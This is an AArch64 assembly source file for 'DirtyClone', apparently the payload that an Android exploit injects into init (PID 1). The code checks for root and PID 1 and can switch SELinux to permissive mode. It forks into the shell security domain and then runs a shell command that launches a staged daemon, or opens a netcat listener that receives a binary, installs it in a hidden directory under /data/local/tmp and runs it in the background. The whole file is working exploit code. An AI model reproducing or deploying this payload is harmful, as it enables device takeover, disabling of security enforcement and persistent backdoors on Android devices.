/*
 * DirtyClone standalone init-side core (AArch64, position independent).
 *
 * Runs inside PID 1 when ~LogMessage is called. Checks uid/tid, probes the
 * abstract socket @dfi_init (owned by the running daemon), optionally sets
 * SELinux permissive, forks, and in the child transitions to shell domain by
 * execing /system/bin/sh. The shell execs the staged daemon when present,
 * otherwise runs a toybox nc loader that receives the daemon binary from the
 * client, installs it under /data/local/tmp/.dirtyclone/dc, and starts it in
 * the background. The daemon binds @dfi_init itself once it runs in shell
 * domain, because SELinux replaces inherited init-domain fds with
 * /sys/fs/selinux/null during the domain transition.
 *
 * Config layout (patched by the client before writing):
 *   dc_core_start + 4 : "DCCF"
 *   dc_core_start + 8 : listener port (host byte order)
 *   dc_core_start + 12: flags (bit 0 = attempt SELinux permissive)
 *   dc_port_env       : "DC_PORT=0x%08x", patched to the listener port
 */

    .arch armv8-a
    .text
    .global dc_core_start
    .global dc_core_end

dc_core_start:
    b       dc_code

dc_magic:
    .ascii  "DCCF"
dc_config_port:
    .word   31337
dc_config_flags:
    .word   0

    .balign 4
dc_name:
    .byte   0
    .asciz  "dfi_init"
    .balign 4
dc_attr_exec:
    .asciz  "/proc/self/attr/exec"
    .balign 4
dc_shell_ctx:
    .asciz  "u:r:shell:s0"
    .balign 4
dc_enforce:
    .asciz  "/sys/fs/selinux/enforce"
    .balign 4
dc_sh_path:
    .asciz  "/system/bin/sh"
    .balign 4
dc_sh_c:
    .asciz  "-c"
    .balign 4
dc_port_env:
    .asciz  "DC_PORT=0x00000000"
    .balign 4
dc_path_env:
    .asciz  "PATH=/system/bin"
    .balign 4
dc_cmd:
    .asciz  "if [ -x /data/local/tmp/.dirtyclone/dc ] && /data/local/tmp/.dirtyclone/dc --version >/dev/null 2>&1; then exec /data/local/tmp/.dirtyclone/dc --daemon --port $DC_PORT; fi; mkdir -p /data/local/tmp/.dirtyclone; exec /system/bin/nc -l -s 127.0.0.1 -p $DC_PORT /system/bin/sh -c 'echo DCL1; cat > /data/local/tmp/.dirtyclone/dc.tmp && chmod 755 /data/local/tmp/.dirtyclone/dc.tmp && mv /data/local/tmp/.dirtyclone/dc.tmp /data/local/tmp/.dirtyclone/dc; /data/local/tmp/.dirtyclone/dc --daemon --port $DC_PORT &'"
    .balign 4

dc_code:
    mov     x8, #174                /* __NR_getuid */
    svc     #0
    cbnz    w0, dc_out

    mov     x8, #178                /* __NR_gettid */
    svc     #0
    cmp     w0, #1
    b.ne    dc_out

    /* Probe @dfi_init: bind fails with EADDRINUSE while a daemon is alive.
     * Release the name before forking; the daemon binds it in shell domain. */
    mov     x0, #1                  /* AF_UNIX */
    mov     x1, #1                  /* SOCK_STREAM */
    mov     x2, xzr
    mov     x8, #198                /* __NR_socket */
    svc     #0
    tbnz    x0, #63, dc_out
    mov     x14, x0
    sub     sp, sp, #32
    mov     w9, #1                  /* AF_UNIX */
    strh    w9, [sp]
    adr     x9, dc_name
    ldr     x10, [x9]
    stur    x10, [sp, #2]
    ldr     x10, [x9, #8]
    stur    x10, [sp, #10]
    mov     x0, x14
    mov     x1, sp
    mov     x2, #11                 /* 2 + 1 + 8 */
    mov     x8, #200                /* __NR_bind */
    svc     #0
    add     sp, sp, #32
    tbnz    x0, #63, dc_out_close
    mov     x0, x14
    mov     x8, #57                 /* __NR_close */
    svc     #0

    adr     x9, dc_config_flags
    ldr     w10, [x9]
    tbz     w10, #0, dc_no_selinux
    mov     x0, #-100
    adr     x1, dc_enforce
    mov     x2, #1
    movk    x2, #8, lsl #16         /* O_WRONLY | O_CLOEXEC */
    mov     x3, xzr
    mov     x8, #56                 /* __NR_openat */
    svc     #0
    tbnz    x0, #63, dc_no_selinux
    mov     x9, x0
    sub     sp, sp, #16
    mov     w11, #0x30              /* '0' */
    strb    w11, [sp]
    mov     w11, #0x0a              /* '\n' */
    strb    w11, [sp, #1]
    mov     x0, x9
    mov     x1, sp
    mov     x2, #2
    mov     x8, #64                 /* __NR_write */
    svc     #0
    add     sp, sp, #16
    mov     x0, x9
    mov     x8, #57                 /* __NR_close */
    svc     #0
dc_no_selinux:

    mov     x0, #0x11               /* SIGCHLD */
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #220                /* __NR_clone */
    svc     #0
    tbnz    x0, #63, dc_out_close
    cbnz    w0, dc_parent

    /* ---- child ---- */
    sub     sp, sp, #512

    mov     x0, #64
    add     x1, sp, #32
    mov     x8, #158                /* __NR_getgroups */
    svc     #0
    cmp     x0, #64
    b.hi    dc_groups_ready
    add     x2, sp, #32
    add     x2, x2, x0, lsl #2
    mov     w3, #2000               /* AID_SHELL, write /data/local/tmp */
    str     w3, [x2]
    mov     w3, #9997               /* AID_EVERYBODY */
    str     w3, [x2, #4]
    mov     w3, #1015               /* AID_SDCARD_RW */
    str     w3, [x2, #8]
    add     x0, x0, #3
    add     x1, sp, #32
    mov     x8, #159                /* __NR_setgroups */
    svc     #0
dc_groups_ready:

    mov     x0, #-100
    adr     x1, dc_attr_exec
    mov     x2, #1
    movk    x2, #8, lsl #16         /* O_WRONLY | O_CLOEXEC */
    mov     x3, xzr
    mov     x8, #56                 /* __NR_openat */
    svc     #0
    tbnz    x0, #63, dc_exec
    mov     x9, x0
    adr     x1, dc_shell_ctx
    mov     x2, #12
    mov     x0, x9
    mov     x8, #64                 /* __NR_write */
    svc     #0
    mov     x0, x9
    mov     x8, #57                 /* __NR_close */
    svc     #0

dc_exec:
    /* envp at sp+304, argv at sp+336. */
    adr     x9, dc_path_env
    str     x9, [sp, #304]
    adr     x9, dc_port_env
    str     x9, [sp, #312]
    str     xzr, [sp, #320]
    adr     x9, dc_sh_path
    str     x9, [sp, #336]
    adr     x9, dc_sh_c
    str     x9, [sp, #344]
    adr     x9, dc_cmd
    str     x9, [sp, #352]
    str     xzr, [sp, #360]
    adr     x0, dc_sh_path
    add     x1, sp, #336
    add     x2, sp, #304
    mov     x8, #221                /* __NR_execve */
    svc     #0
    mov     x0, #127
    mov     x8, #93                 /* __NR_exit */
    svc     #0

dc_parent:
    b       dc_out

dc_out_close:
    mov     x0, x14
    mov     x8, #57                 /* __NR_close */
    svc     #0
dc_out:
    /* generated epilogue + RET are appended here at patch time */

dc_core_end:
    .balign 4
